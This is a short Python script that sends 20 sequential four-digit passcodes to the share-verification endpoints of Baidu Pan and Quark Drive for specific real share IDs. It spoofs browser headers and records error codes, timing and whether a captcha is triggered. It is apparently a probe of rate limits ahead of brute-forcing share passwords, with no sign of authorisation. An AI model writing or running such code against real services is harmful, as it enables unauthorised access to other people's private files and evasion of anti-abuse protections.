import requests, json, time, collections
UA = {"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"}
s = requests.Session(); s.headers.update(UA)
surl="yCCeNMb0FNCJKDIE6EASYA"
r0 = s.get(f"https://pan.baidu.com/share/init?surl={surl}", timeout=20)
codes = [f"{i:04d}" for i in range(1000,1020)]
cnt = collections.Counter(); t0=time.time(); cap=None
for c in codes:
    t=int(time.time()*1000)
    r = s.post(f"https://pan.baidu.com/share/verify?surl={surl}&t={t}&channel=chunlei&web=1&app_id=250528&clienttype=0",
               data={"pwd":c,"vcode":"","vcode_str":""}, timeout=20,
               headers={"Referer": r0.url, "X-Requested-With":"XMLHttpRequest"})
    j = r.json(); cnt[j.get("errno")] += 1
    if "验证码" in r.text or "vcode" in r.text: cap = r.text[:200]
print("BAIDU 20 wrong: time=%.1fs" % (time.time()-t0), dict(cnt), "captcha_hit:", cap)
# quark
qcnt = collections.Counter(); t0=time.time(); cap=None
for i in range(1000,1020):
    r = s.post("https://drive-pc.quark.cn/1/clouddrive/share/sharepage/token?pr=ucpro&fr=pc",
               json={"pwd_id":"50f95054d569","passcode":f"{i:04d}"}, timeout=20,
               headers={"Referer":"https://pan.quark.cn/","Origin":"https://pan.quark.cn"})
    j = r.json(); qcnt[(j.get("status"), j.get("code"), j.get("message"))] += 1
    if "验证" in r.text or "captcha" in r.text.lower(): cap = r.text[:200]
print("QUARK 20 wrong: time=%.1fs" % (time.time()-t0), dict(qcnt), "captcha_hit:", cap)
